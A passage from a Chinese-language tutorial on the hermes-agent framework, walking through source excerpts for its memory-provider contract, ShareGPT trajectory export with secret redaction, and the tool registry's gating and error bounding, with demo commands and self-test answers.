# ── hermes-agent/agent/memory_provider.py（第 131–150 行，文件共 326 行）
class MemoryProvider(ABC):
    """Abstract base class for memory providers.

    Multiplexing contract (#140058). One gateway process can serve several profiles, and each agent's
    ``MemoryManager`` owns its own provider instance, initialized for one profile. A provider must:

    - hand every load a NEW instance (``register(ctx)`` / the loader constructs one per agent). The
      manager refuses an instance another profile's manager already bound, rather than rebinding it;
    - bind every store, path, client, bank or tenant from ``initialize()``'s ``hermes_home`` (and
      scoped secrets read during ``initialize``) and keep that binding on the instance;
    - keep no profile-specific mutable state at module or class level, and never "rebind" a shared
      binding per call: two profiles' calls interleave on different threads.

    The manager runs tool calls and lifecycle hooks only from the profile the instance was initialized
    for (refusing callers that name another profile, or none on a multiplexed process), runs its
    background hooks under that profile's ``HERMES_HOME``, and passes ``hermes_home`` /
    ``agent_identity`` / ``caller_gsk`` to ``handle_tool_call`` when it accepts ``**kwargs``. Those
    keywords name the same profile the instance is bound to; they are not a reason to rebind. Core
    cannot see inside a provider: one that keeps a process-wide binding still breaks this contract.
    """
```

逐段看：`name` 是短标识（builtin/honcho/hindsight 等）；`is_available` 只查配置与依赖、不发网络请求；`initialize` 在 agent 启动时建连，kwargs 带 hermes_home、platform、agent_context（primary/subagent/cron/flush，非 primary 语境跳过写入）等。ABC 还规定了系统 prompt 块、按需召回、轮末同步、工具挂载与回调钩子；`pre_compress_checkpoint_api_version` 标记提供者是否在压缩前做可持久化 checkpoint。

管理器侧的口径很简洁：内置提供者永远第一，外部最多一个，一个提供者的失败不拖垮另一个：

```
# ── hermes-agent/agent/memory_manager.py（第 205–210 行，文件共 998 行）
class MemoryManager:
    """Builtin provider (always first) plus at most one external provider.

    Failures in one provider never block the other: every fan-out hook logs and
    swallows per-provider exceptions.
    """
```

逐段看：`MemoryManager` 注释明确"Builtin provider (always first) plus at most one external provider"；fan-out 到各钩子时按提供者记录异常并吞掉，单点失败不阻塞其他记忆面。真实工程还有预置超时、后台单线程执行器、按 home 隔离的卡死闸门：一个 profile 的后端挂起不会让另一个 profile 的同步被静默饿死。

mini 版把单选约束落在 `add_provider`：不可用直接拒绝；已有提供者再注册就抛 `ProviderConflictError`，消息里点明内置记忆仍并行工作：

```
# ── mini_hermes/memory.py（第 251–259 行，文件共 285 行）
    def add_provider(self, provider: MemoryProvider) -> None:
        if not provider.is_available():
            raise ProviderConflictError(f"提供者 {provider.name} 不可用")
        if self.providers:
            raise ProviderConflictError(
                f"同时只能激活一个外部记忆提供者（已有 {self.providers[0].name}，拒绝 {provider.name}）；"
                "内置 MEMORY.md/USER.md 仍会并行工作"
            )
        self.providers.append(provider)
```

逐段看：`is_available` 为假先拒；`self.providers` 非空再 add 抛冲突，列出已有提供者名称与被拒名称；内置 `MemoryStore` 不在这个列表里——它永远在。`build_system_prompt` 先拼 MEMORY.md/USER.md，再追加各提供者的 `system_prompt_block`；`prefetch_all` 只取召回文本进当轮 volatile 层，不落内置库；`sync_all` 在轮末把回合回写提供者。

多 profile 复用契约：一个网关进程可服务多个 profile，每个 MemoryManager 持有自己的提供者实例；提供者在 `initialize()` 绑定本 profile 的 hermes_home 与凭据，不在模块或类级别留跨 profile 可变状态，线程交错时不发生串绑定。prefetch 有独立超时与后台单线程执行器，同步回合按 FIFO 排空，关闭时报告被放弃的写入与召回数量。

插件上下文里的同一约束：`PluginContext.select_memory_provider` 在插件层面再守一道单选：已有插件选过提供者时，后到的插件抛 `PluginConflictError`，带上先选插件与提供者名称。上下文引擎走同构约束：`select_context_engine` 只允许一个 `ContextEngine` 实现替换默认压缩引擎。ContextEngine ABC 规定引擎必须维护 token 计数、阈值与压缩参数（`last_prompt_tokens / threshold_tokens / protect_first_n / protect_last_n` 等），`should_compress` 决定本轮是否压缩；换引擎不改 agent 循环，只换压缩策略。

提供者能力面与失败隔离：ABC 除召回与同步外还挂了一组钩子：`on_turn_start` 回合开始通知、`get_tool_schemas / handle_tool_call` 让提供者暴露自己的工具并接管调用、`shutdown` 释放连接；`is_available` 只查配置与依赖、不发网络请求。MemoryManager fan-out 到每个钩子时按提供者捕获异常，一个后端超时或报错只记日志，不影响内置记忆和其他钩子。ContextEngine ABC 规定引擎必须自维护 `last_prompt_tokens / threshold_tokens / protect_first_n / protect_last_n` 等状态，`update_from_response` 每轮更新用量、`should_compress` 给出压缩判定；替换引擎时循环侧不感知内部策略，只看到一份计数与结论。

Honcho 式用户建模的定位：这类提供者在外部持续维护一份随对话演化的用户模型（倾向、术语、决策风格），每轮 prefetch 召回相关画像提示、轮末 sync 回写更新。它加深的是"用户是谁"，不把内置 MEMORY.md 的稳定事实搬进外部；内置配额仍收最关键、每轮必带的事实。企业内网私有化场景下，提供者接口也意味着可以把召回指向内部知识库，而不是把对话明细外传。

为什么这样设计 / 代价是什么：抽象加单选，换来记忆后端可插拔、多 profile 隔离；代价是多一个外部后端就多一份可用性与超时管理，召回质量依赖提供者自身。单选约束避免多个外部提供者的召回文本互相覆盖、prompt 归属不清；内置与外部并行，保证外部后端不可用时 agent 仍有基础记忆。这条扩展面在第 28 章综合案例里会接到"成本 Agent 挂内部知识笔记"的具体场景。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_16
```

或单独运行：

```
python demos\demo_16_memory_provider.py
```

应看到快照 `outputs/expected/demo_16_memory_provider.txt` 的关键输出：

- 并行注入：`- system_prompt 构建: # MEMORY.md` 下接用户偏好，再出现 `- [external:notes] 共 2 条知识笔记；当问题涉及这些主题时会自动召回。`

- 按需召回：`- recall: [external:notes recall]` 下挂"线束选型: 含税单价口径…"，提供者收到的查询为 `['线束选型 对比方案']`。

- 单选冲突：`- 第二个提供者被拒: ProviderConflictError: 同时只能激活一个外部记忆提供者（已有 notes，拒绝 wiki）；内置 MEMORY.md/USE`，激活提供者仍为 `['notes']`。

- 能力面：`- tool_schemas 为空: True`，`is_available: True`。

### 五、自测题与答案

1. 外部提供者和内置 MEMORY.md 是什么关系？提供者能覆盖内置记忆吗？

答案：并行注入 volatile 层，内置永远第一，外部最多一个；提供者不能覆盖内置。`build_system_prompt` 先拼两份内置文件再追加提供者块，`add_provider` 冲突时内置存储照常工作。

2. 为什么记忆提供者要单选，而不是允许挂载多个外部提供者各自召回？

答案：多提供者召回文本会互相覆盖、prompt 归属与优先级不清，异常面也翻倍；单选把记忆面收敛成"内置 + 一个外部"，冲突在 MemoryManager 与插件上下文两处都拦截。真实工程按 profile 隔离实例，避免多路复用线程交错串绑定。

3. Honcho 式用户建模提供者和内置 USER.md 的分工是什么？

答案：USER.md 收每轮必带的关键画像事实、受字符配额约束；用户建模提供者在外部持续演化画像，prefetch 按需召回相关倾向，不替代内置配额。前者是随身快照，后者是外部演化模型。

4. （面试追问）替换默认压缩引擎为什么也要走插件单选，而不是多个引擎叠加？

答案：压缩策略（阈值、保护头尾条数、摘要模型）互相冲突，叠加会让"本轮是否压缩、压哪些消息"出现两套判定；`ContextEngine` 单选保证循环侧只看到一份 token 计数与 `should_compress` 结论，插件可替换默认引擎但不并存。

## 第 17 章 轨迹与训练数据闭环

这一章讲学习闭环的最后一环：会话怎样导出成 ShareGPT 格式轨迹，哪些字段进轨迹，导出前怎样脱敏与控体积，以及批量运行（batch_runner）怎样把多条任务轨迹打成数据集。对应案例 `demos/demo_17_trajectory_export.py`，快照 `outputs/expected/demo_17_trajectory_export.txt`，教学内核 `mini_hermes/trajectory.py`。

### 一、本章目标与前置

1. 说清 ShareGPT 轨迹结构：`conversations` 数组，`from` 取 system/human/gpt/tool，工具调用与结果折成文本块；`meta` 记格式、轮次、task_id、valid 与 completed 标记。

2. 掌握导出边界的脱敏：密钥、邮箱、手机号、口令在持久化边界统一打码；嵌入的工具调用 JSON 先解码再按字段脱敏。

3. 理解为什么 harness 要内建轨迹导出：复盘评测、回归测试、微调/蒸馏数据三条用途；批量导出逐条校验结构合法性并打 task_id。

前置：第 0.3 节统一消息格式与角色交替规则；第 13 章会话持久化；第 16 章外部提供者与非 primary 语境的写入边界。需要先读 `mini_hermes/trajectory.py` 的 `to_sharegpt / validate_sharegpt / save_trajectory`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 轨迹（trajectory） | 一次回合里的消息序列（含工具调用、推理）导出成的可复用记录 | `agent/trajectory.py` |
| ShareGPT 格式 | 对话数据集通用 JSON 结构：`conversations: [{from, value}]` | `to_sharegpt` |
| redaction | 落盘前对密钥/邮箱/手机/口令等敏感文本打码 | `redact_trajectory_value` |
| completed 标记 | 轨迹是否完整结束；未完成轨迹进 failed 文件 | `save_trajectory(completed=...)` |
| batch_runner | 对 JSONL 任务集并行跑 agent、逐条产出轨迹的入口 | `batch_runner.py` |
| 轨迹校验器 | 检查角色序列、首尾回合、非空文本等结构合法性 | `validate_sharegpt` |

### 三、真实源码逐段讲解

结论先行：前面十五章的机制都在"让 agent 越用越好"，轨迹导出回答最后一问：用过的会话怎样变成可复盘、可评测、可训练的数据。轨迹在持久化边界统一脱敏，结构按 ShareGPT 折叠，批量运行逐条打标并校验合法性。

脱敏递归作用在任意轨迹值上。字符串走文本脱敏，list/dict 递归进入，保证打码标记不会破坏 JSON 语法：

```
# ── hermes-agent/agent/trajectory.py（第 57–65 行，文件共 115 行）
def redact_trajectory_value(value: Any) -> Any:
    """Redact string leaves without allowing redaction markers to change JSON syntax."""
    if isinstance(value, str):
        return _redact_text(value)
    if isinstance(value, list):
        return [redact_trajectory_value(item) for item in value]
    if isinstance(value, dict):
        return {key: redact_trajectory_value(item) for key, item in value.items()}
    return value
```

逐段看：`redact_trajectory_value` 对 str 调 `_redact_text`，list 逐项递归，dict 逐键递归；非字符串原值返回。`_redact_text` 先识别嵌入的 `<tool_call>/<tool_response>` JSON 块，解码后按字段脱敏再序列化，避免纯文本正则把 JSON 的引号和括号吃掉（源码注释对应"KEY=***"吞掉 `"}}`"的问题）。口令、密钥、邮箱、手机号等由中央脱敏器统一处理。

落盘是追加写 JSONL，完成/失败分文件，写前再脱一遍敏：

```
# ── hermes-agent/agent/trajectory.py（第 93–113 行，文件共 115 行）
def save_trajectory(trajectory: list[dict[str, Any]], model: str, completed: bool, filename: str | None = None):
    """Append a ShareGPT-format entry to a JSONL file (default trajectory_samples.jsonl / failed_trajectories.jsonl by ``completed``)."""
    if filename is None:
        filename = "trajectory_samples.jsonl" if completed else "failed_trajectories.jsonl"
    entry = {"conversations": trajectory, "timestamp": datetime.now().isoformat(), "model": model, "completed": completed}
    try:
        # Trajectories are durable files and may contain tool arguments or user text.  Apply the
        # central redactor at this persistence boundary regardless of the display/config toggle.
        safe_entry = redact_trajectory_value(entry)
        line = json.dumps(safe_entry, ensure_ascii=False) + "\n"  # serialize before taking the lock
        with open(filename, "a", encoding="utf-8") as f:
            # Gateway sessions and batch workers append to the SAME default file; without an
            # exclusive lock around write+flush, entries larger than one write() interleave and the
            # JSONL stops parsing (#12684).
            _lock_append_handle(f, True)
            try:
                f.write(line)
                f.flush()
            finally:
                _lock_append_handle(f, False)
        logger.info("Trajectory saved to %s", filename)
```

逐段看：`save_trajectory` 默认按 `completed` 选 `trajectory_samples.jsonl` 或 `failed_trajectories.jsonl`；条目带 conversations、时间戳、模型与 completed 标记；`redact_trajectory_value(entry)` 在持久化边界执行，不管显示层或配置开关；多进程/网关共享同一文件时，独占锁包住"写+刷盘"，避免大条目交错导致 JSONL 无法解析（#12684）。失败只记 warning，不让落盘异常打断回合。

mini 版把折叠与校验压成两个函数。`to_sharegpt` 按内部角色映射：user→human，assistant→gpt（推理放 `<think>` 块、工具调用折成 `<tool_call>` 文本），tool→tool：

```
# ── mini_hermes/trajectory.py（第 34–57 行，文件共 107 行）
def to_sharegpt(messages: list[dict[str, Any]], *, system: str | None = None, redact_enabled: bool = True) -> dict[str, Any]:
    """ShareGPT：from ∈ system / human / gpt / tool；工具调用与结果折成文本块附在对应回合。"""
    fix = (lambda s: redact(s)) if redact_enabled else (lambda s: s)
    conv: list[dict[str, str]] = []
    if system:
        conv.append({"from": "system", "value": fix(_one(system))})
    for m in messages:
        role = m.get("role")
        if role == "user":
            if m.get("content"):
                conv.append({"from": "human", "value": fix(_one(M.content_text(m)))})
        elif role == "assistant":
            parts: list[str] = []
            if m.get("reasoning"):
                parts.append(f"<think>\n{fix(m['reasoning'].strip())}\n</think>")
            if M.content_text(m):
                parts.append(fix(M.content_text(m).strip()))
            for tc in m.get("tool_calls") or []:
                parts.append(f'<tool_call>{{"name": "{tc["function"]["name"]}", "arguments": {tc["function"]["arguments"]}}}</tool_call>')
            if parts:
                conv.append({"from": "gpt", "value": "\n".join(parts)})
        elif role == "tool":
            conv.append({"from": "tool", "value": fix(f"[{m.get('name', 'tool')}] " + M.content_text(m).strip())})
    return {"conversations": conv, "meta": {"format": "sharegpt", "turns": sum(1 for c in conv if c["from"] in ("human", "gpt"))}}
```

逐段看：system 单独一条；assistant 回合把 reasoning、正文、tool_calls 拼成一个 gpt 文本块；tool 消息前缀工具名；`meta.turns` 统计 human/gpt 回合数。脱敏开关收敛在 `fix` 回调上：`redact_enabled=True` 时 `fix` 走 `redact`，为假时恒等；`_one()` 只做 strip、不再无条件脱敏，是否打码统一由 `fix` 决定，这样不脱敏的调用方（如内部回放）可以原样拿到文本。`validate_sharegpt` 检查：条目只能是 `{from, value}`、from 取值合法、value 非空、不连续两条 human、不连续两条 gpt、首条为 system 或 human、末条为 gpt、至少一轮 human/gpt。批量导出 `batch_export` 对每条会话跑同一转换与校验，打 `task_id` 与 `valid` 标记。

哪些字段进轨迹：用户文本、助手正文与推理（scratchpad 转 `<think>`）、工具调用名与参数、工具结果；元数据带模型、时间戳、完成标记。工具环境变量、凭据、内部状态对象不进轨迹；非 primary 语境（子代理、cron、flush）按提供者与记忆侧约定控制写入，避免子代理细节灌进主轨迹。

脱敏的两层结构：文本层走正则覆盖密钥、邮箱、手机、口令；嵌入工具调用 JSON 的块先解码成 dict/list，按键名做字段脱敏再序列化，避免纯文本正则把 JSON 的引号、括号吃掉。落盘用独占锁包住写与刷盘，多进程或网关共享同一 JSONL 时大条目不会交错串段；脱敏在持久化边界强制执行，不依赖显示层开关。

未完成轨迹与批量失败结果：`completed=False` 的条目进 failed 文件，不混入成功样本；batch_runner 里任务跑崩、没产出轨迹时返回的是 `trajectory=None` 的失败结果，带任务序号与元数据，而不是伪造一条空对话。推理 scratchpad 在导出时统一转成 `<think>` 标签；子代理、cron 等非 primary 语境按记忆侧约定控制写入，避免后台回合细节灌进主轨迹。批量导出每条独立 agent、独立 task_id，任务间不共享持久记忆，保证样本可复现、可比对。

体积控制：轨迹是数据集原料，过长的工具结果和重复上下文会撑大样本；真实工程在检索片段、工具结果回填处已有长度截断（第 13、20 章），轨迹侧只做结构折叠与脱敏，不做内容摘要；批量运行每条任务独立 agent、独立轨迹，任务间不共享持久记忆（batch 是无记忆评测语境）。

为什么要内建训练数据导出：三条用途——复盘排障（轨迹是事后证据，配合第 27 章回调定位卡住的回合）、回归评测（固定任务集跑 batch，比对轨迹与工具统计）、微调/蒸馏（合法 ShareGPT 样本进数据集）。harness 内建导出，是因为消息格式、工具协议、脱敏边界都在循环侧，外部后处理拿不到同样的内部结构；这也是学习闭环从"自用经验"走到"可沉淀资产"的出口。

为什么这样设计 / 代价是什么：脱敏在落盘边界强制执行，代价是正则可能漏覆盖新型敏感字段，需要中央脱敏器持续维护；ShareGPT 折叠把结构化工具调用压成文本块，代价是训练侧要重新解析工具协议。轨迹闭环反过来约束前面的机制：记忆、技能、子代理的写入边界越清晰，导出的样本越干净——这也是第 28 章综合案例把轨迹导出接回每周任务的原因。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_17
```

或单独运行：

```
python demos\demo_17_trajectory_export.py
```

应看到快照 `outputs/expected/demo_17_trajectory_export.txt` 的关键输出：

- 脱敏结果：`- redact 密钥: key=sk-***REDACTED***`，`- redact 邮箱: ***@***`，`- redact 手机: ***PHONE***`，`- redact 口令: password=***REDACTED***`。

- 角色序列：`- from 序列: ['system', 'human', 'gpt', 'tool', 'gpt']`，tool 条目为 `[calc] 差价 12.5，凭据 sk-***REDACTED***`。

- 校验：`- 合法轨迹 errors: []`；连续 human 报 `[1] 连续两条 human`，末条非 gpt 报 `末条必须是 gpt`。

- 落盘与批量：`- completed 标记: True`；批量两条 `task_001 / task_002`，`valid: true`，轮次分别为 3 与 2。

### 五、自测题与答案

1. ShareGPT 轨迹里 assistant 的推理和工具调用放在哪里？

答案：推理折成 `<think>...</think>` 文本块，工具调用折成 `<tool_call>{"name": ..., "arguments": ...}</tool_call>`，与助手正文同属一个 gpt 回合；工具结果以 `tool` 条目返回，前缀工具名。mini 对应 `to_sharegpt` 的 assistant 分支。

2. 轨迹脱敏为什么要在落盘边界统一做，而不是靠显示层或作者自觉？

答案：轨迹是持久化数据集，一旦明文落盘就可能被后续训练/分享带出；脱敏在 `save_trajectory` 入口对整个 entry 递归执行，不依赖配置开关。嵌入工具调用 JSON 先解码再按字段脱敏，避免文本正则破坏 JSON 语法。

3. 哪些情况会被 `validate_sharegpt` 判为非法轨迹？

答案：结构不是 from/value、from 取值越界、value 为空、连续两条 human 或 gpt、首条不是 system/human、末条不是 gpt、缺少 human/gpt 回合。批量导出据此打 `valid` 标记，不合格样本不进数据集。

4. （面试追问）batch_runner 跑出来的轨迹为什么不共享持久记忆？这对数据集质量有什么意义？

答案：batch 是无记忆评测/蒸馏语境，每个任务独立 agent、独立轨迹，避免上一条任务的记忆污染下一条样本；任务间不共享上下文，轨迹可复现、可比对，工具统计与回合序列对应单一任务，回归评测和微调样本都更干净。

# 第四篇 工具、执行后端与沙箱边界

## 第 18 章 工具注册表：导入即注册

这一章讲 Hermes 工具系统的中枢：注册表（tool registry）如何在导入期完成 schema 收集、运行期完成分发（dispatch）、可用性门控（check_fn）与错误统一包装，并对照案例 `demos/demo_18_registry.py` 验证漏登记检测、门控关闭工具与错误回填。

### 一、本章目标与前置

1. 理解“导入即注册”（register-at-import）的注册模型：注册表本身不 import 任何工具文件，每个工具文件在被导入时把自己的 schema、handler、可用性检查回调交回注册表，避免双向循环依赖。

2. 掌握注册表承担的四件事：schema 收集、按名分发、`check_fn` 可用性门控（带 TTL 缓存）、异常结果统一包装成工具结果，保证单个工具炸掉不会把循环炸掉。

3. 弄清四个 agent 级拦截工具（`todo_list`、`memory`、`session_search`、`delegate_task`）为什么不走注册表，而由 agent 循环内联执行。

前置：第 6、7 章的单轮生命周期与工具执行回填顺序；需要先读 `mini_hermes/registry.py` 的 `ToolRegistry` 与 `ToolEntry` 结构。真实源码对应 `tools/registry.py`（`ToolRegistry`、`ToolEntry`、`discover_builtin_tools`）与 `tools/calls.py`（`_AGENT_LOOP_TOOLS`）。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 注册表（ToolRegistry） | 进程内单例，集中收集工具 schema、handler 与可用性检查，是模型工具调用唯一分发入口 | 全章主线 |
| 导入即注册（register-at-import） | 工具模块在被 `importlib.import_module` 导入时，模块级代码调用 `registry.register(...)` 把自己登记进去 | `discover_builtin_tools` 流程 |
| check_fn | 零参回调，探测可选子系统（Docker、浏览器 SDK、远端服务）是否就绪，返回布尔值；注册表带 TTL 缓存其结论 | `check_status` 门控 |
| ToolEntry | 一条工具的元数据记录：名称、工具集（toolset）、schema、handler、check_fn、超时与参数约束等 | 注册表内部数据结构 |
| 分发（dispatch） | 按工具名取出 handler、过门控、执行、把返回值或异常归一化成工具结果文本的过程 | `ToolRegistry.dispatch` |
| agent 级拦截工具 | 直接读写 agent 自身状态（待办、记忆、历史检索、子代理）的工具，由循环内联处理，不进注册表 | `_AGENT_LOOP_TOOLS` |
| 错误包装（error wrapping） | 把 handler 抛出的异常压成有界错误文本，截断到 `_MAX_TOOL_ERROR_CHARS` 上限后回填，避免异常堆栈撑爆上下文 | 分发边界 |

### 三、真实源码逐段讲解

1. 注册表是无依赖的中枢，导入链不形成环。 真实 `tools/registry.py` 的模块头注释把设计意图写得很直白：每个工具文件在 import 时调用 `registry.register()` 声明 schema、handler、工具集归属与可用性检查；注册表本身不 import 任何工具文件，`tools/schemas.py` 与 `tools/calls.py` 反过来同时依赖注册表，这样导入图是单向的、不会循环。这条约束的代价是：新增一个内置工具，必须同时在工具文件里登记、在发现清单里登记，漏一个就靠静态检查兜底——源码注释里指明 `scripts/check_tool_discovery.py`（被 `just check` 调用）会扫描 `tools/` 下注册了工具却没列入清单的模块并失败。

2. 错误体有界，上限 2048 字符。 真实工程把回填给模型上下文的工具错误体压在固定上限内：静态消息本身很短，只有“插值进异常文本的长串”才需要截断；日志里保留更长前缀，上下文里只给截断后的版本。

```
# ── hermes-agent/tools/registry.py（第 49–63 行，文件共 1200 行）
# Cap on a tool error body; only trims runaway interpolated exceptions (static msgs are ~115 chars).
_MAX_TOOL_ERROR_CHARS = 2048
_TOOL_ERROR_TRUNCATION_MARKER = "… [truncated]"
# Logs keep more of the body than the model sees, but still a bounded amount.
_MAX_LOGGED_ERROR_CHARS = 8192


def _bound_error_text(text: str) -> str:
    """Bound an error body destined for model context; logs keep a longer prefix."""
    if len(text) <= _MAX_TOOL_ERROR_CHARS:
        return text
    logger.debug(
        "tool error body truncated for context (%d chars): %s",
        len(text), text[:_MAX_LOGGED_ERROR_CHARS])
    return text[:_MAX_TOOL_ERROR_CHARS] + _TOOL_ERROR_TRUNCATION_MARKER
```

`_MAX_TOOL_ERROR_CHARS = 2048` 对应 `mini_hermes/registry.py` 的 `MAX_TOOL_ERROR_CHARS = 2048`。截断标记 `… [truncated]` 同时出现在两侧；真实工程还多一层 `_bound_json_error_result`：有些 handler 直接 `json.dumps({"error": str(exc)})` 绕过了 `tool_error` 的截断，所以分发边界还要再扫一遍 JSON 结果里的 `error` 字段，防止超长错误跨重试一轮轮堆叠。

3. 发现流程按固定清单导入，单模块失败不拖垮其余。 `discover_builtin_tools()` 遍历一份按导入顺序固定好的 `_TOOL_MODULES` 元组，逐个 `importlib.import_module`；某个模块导入抛异常只记一条 warning 并跳过，其余工具照常注册。顺序固定还有一个生产原因：真实注册表里同名同工具集的重复登记会静默覆盖，清单顺序就是覆盖顺序的唯一依据。

```
# ── hermes-agent/tools/registry.py（第 129–148 行，文件共 1200 行）
def discover_builtin_tools() -> list[str]:
    """Import the built-in tool modules and return the names of those that imported. A module that
    fails to import is logged and skipped, so the rest still register."""
    from agent.safe_worker_policy import safe_worker_enabled
    if safe_worker_enabled():
        # Toolset filtering happens AFTER import. Keep the troubleshooting worker's
        # import graph closed over reviewed core tools, not plugin-backed wrappers.
        # Core approval/redaction stay intact.
        module_names = ["tools.builtin.files.tool", "tools.terminal_tool", "tools.process_manage_tool"]
        for module_name in module_names:
            importlib.import_module(module_name)
        return module_names
    imported: list[str] = []
    for mod_name in _TOOL_MODULES:
        try:
            importlib.import_module(mod_name)
            imported.append(mod_name)
        except Exception as e:
            logger.warning("Could not import tool module %s: %s", mod_name, e)
    return imported
```

对照 `mini_hermes/registry.py` 的 `discover()`：教学镜像让每个工具模块暴露 `TOOL_NAMES` 与 `register(registry)`，导入后核对声明的名字是否都真的登记了；缺一个就抛 `MissingRegistrationError`。这正是真实 `just check` 脚本在静态期做的事——mini 把它做进了运行时发现流程，便于在案例里直接看到“漏登记被拦住”的行为。

4. 可用性门控：check_fn 带缓存，异常按不可用处理。 可选子系统（浏览器、Docker 后端、远端 MCP 服务）不一定就绪，因此每条工具记录可挂一个 `check_fn`。注册表不每次调用都跑探测，而是按 TTL 缓存结论：缓存期内直接返回上次结果；探测抛异常同样判为不可用，而不是把异常冒泡到工具列表构建阶段。

```
# ── mini_hermes/registry.py（第 94–118 行，文件共 159 行）
    def check_status(self, name: str) -> tuple[bool, str]:
        entry = self._tools.get(name)
        if entry is None:
            return False, "unknown_tool"
        if entry.check_fn is None:
            return True, "no_check"
        cached = self._check_cache.get(name)
        if cached and cached[0] > self.clock:
            return cached[1], cached[2]
        try:
            ok = bool(entry.check_fn())
            reason = "ok" if ok else "check_fn_false"
        except Exception as exc:  # check_fn 抛异常 → 该工具不可用，但不拖垮其他工具
            ok, reason = False, f"check_fn_error:{type(exc).__name__}"
        self._check_cache[name] = (self.clock + entry.check_fn_ttl, ok, reason)
        return ok, reason

    def invalidate_checks(self) -> None:
        self._check_cache.clear()

    def available(self) -> list[str]:
        return [n for n in self._tools if self.check_status(n)[0]]

    def unavailable(self) -> dict[str, str]:
        return {n: self.check_status(n)[1] for n in self._tools if not self.check_status(n)[0]}
```

这里要注意 mini 版与真实工程的两处加厚（mini 版简化）：真实工程的 TTL 是 30 秒（`_CHECK_FN_TTL_SECONDS`），并且带一个 60 秒“抖动宽限”——最近成功过的探测在宽限窗口内临时失败（比如 `docker version` 在负载下超时）会沿用上次成功结论，避免一次抖动把整组工具从 agent 列表里抹掉；宽限过后仍失败才如实降级。真实工程还给探测线程加了 10 秒超时上限，探测永不响应时后续调用直接判不可用，而不是一直 parked 住第一个回合。mini 版只保留“TTL 缓存 + 异常不可用”的主干，宽限与超时留作读源码时的加厚点。

5. 分发边界：任何 handler 异常都被包装成 ToolResult，不炸循环。 分发时先查工具是否存在、再过门控；存在且可用才调用 handler；`TypeError` 参数错误与其余异常分别归类，统一压成错误文本，错误文本再走有界截断。成功与失败都写进 `dispatch_log`，供排障与可观测回溯。

```
# ── mini_hermes/registry.py（第 128–151 行，文件共 159 行）
    def dispatch(self, name: str, arguments: dict[str, Any] | None = None) -> ToolResult:
        arguments = arguments or {}
        entry = self._tools.get(name)
        if entry is None:
            res = ToolResult(ok=False, content="", error=f"未知工具: {name}")
        elif not self.check_status(name)[0]:
            res = ToolResult(ok=False, content="", error=f"工具 {name} 当前不可用（{self.check_status(name)[1]}）")
        else:
            try:
                value = entry.handler(**arguments)
                text = value if isinstance(value, str) else str(value)
                res = ToolResult(ok=True, content=text)
            except TypeError as exc:
                res = ToolResult(ok=False, content="", error=self._bound(f"参数错误: {exc}"))
            except Exception as exc:  # 统一包装：任何工具异常都不能把循环炸掉
                res = ToolResult(ok=False, content="", error=self._bound(f"{type(exc).__name__}: {exc}\n{traceback.format_exc(limit=2)}"))
        self.dispatch_log.append({"name": name, "ok": res.ok, "chars": len(res.content), "error": res.error})
        return res

    @staticmethod
    def _bound(text: str) -> str:
        if len(text) <= MAX_TOOL_ERROR_CHARS:
            return text
        return text[:MAX_TOOL_ERROR_CHARS - 14] + "… [truncated]"
```

真实工程的 `dispatch()` 在此之外还做了参数校验（`arg_validation`）、异步 handler 经 `run_async()` 桥接、hosted 作用域的拒绝默认（deny-by-default），以及错误文本净化（去掉框架令牌、CDATA、代码块围栏这类结构噪声）；mini 版只保留“未知工具 / 门控失败 / 成功 / 异常包装”四条主干路径。

6. 四个 agent 级拦截工具为什么不进注册表。 注册表分发的是“外部动作”：读文件、跑命令、查网页。但 `todo_list`、`memory`、`session_search`、`delegate_task` 这四个工具读写的是 agent 自身状态——待办列表、有界记忆、会话检索库、子代理调度——它们的执行需要拿到 agent 实例上的内存对象，而注册表只有 handler 引用，拿不到这些状态。因此真实工程在 `tools/calls.py` 里把它们列成 `_AGENT_LOOP_TOOLS`，由 agent 循环在分发前按名拦截，内联执行；注册表即便收到这些名字也只返回 stub 错误。

```
# ── hermes-agent/tools/calls.py（第 70–79 行，文件共 656 行）
# Intercepted by the agent loop (need agent-level state); dispatch returns a stub error.
_AGENT_LOOP_TOOLS = {"todo_list", "memory", "session_search", "delegate_task"}


# Legacy tool-name aliases imported from session_rules.tool_call_entries above (name pinned by model_tools facade).


_READ_SEARCH_TOOLS = {"read_file", "search_files"}
```

`mini_hermes/loop.py` 的 `_exec_one_tool` 与 `_run_agent_loop_tool` 复刻了这条分支：名字命中 `AGENT_LOOP_TOOLS` 就走内联处理，否则才进 `pipeline.call()` 交给注册表分发。

为什么这样设计 / 代价是什么。 把注册表做成无依赖中枢、工具文件自登记，换来的是工具可以按模块自由拆分、插件与 MCP 工具也能走同一套注册面；代价是“新增工具必须双边登记”，少一边就要靠静态检查脚本兜底，漏网工具在运行期才表现为“模型说没有这个工具”。门控缓存换来的是回合内不重复跑慢探测，代价是后端刚被关掉时，TTL 窗口内工具仍可能被 advertised，模型发出调用后才吃到“不可用”结果——这也是真实工程用宽限窗口和日志告警去对冲的失败路径，第 25 章讲无人值守时还会回到这条取舍。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_18_registry
```

快照 `outputs/expected/demo_18_registry.txt` 的关键输出：

```
- 第一次 check: (True, 'ok')
- 缓存期内第二次 check（不再调 gate）: (True, 'ok')
- gate 调用次数: 1
- 异常按不可用: (False, 'check_fn_error:RuntimeError')
- discover 缺登记: MissingRegistrationError: 声明 beta 但未登记
- AGENT_LOOP_TOOLS: ['delegate_task', 'memory', 'session_search', 'todo_list']
```

可以对照观察到三条主干：TTL 缓存期内 `gate` 只被调一次；门控抛异常的 `flaky` 进入 `unavailable`；声明了 `beta` 却没登记的模块在 `discover` 阶段被 `MissingRegistrationError` 拦住。

### 五、自测题与答案

1. 为什么注册表自己不 import 工具文件，而要工具文件在导入时反过来注册自己？

答案：注册表是所有工具模块的公共上游，若它再 import 工具文件，导入链就会形成环。自登记模型让导入图单向化：注册表 → 工具文件 → 注册表类型，`schemas.py`/`calls.py` 最后同时依赖两侧（依据：`tools/registry.py` 模块头注释；mini 对照 `mini_hermes/registry.py` 的 `register`）。

2. `check_fn` 探测抛异常时，注册表为什么判工具不可用而不是把异常冒泡出去？

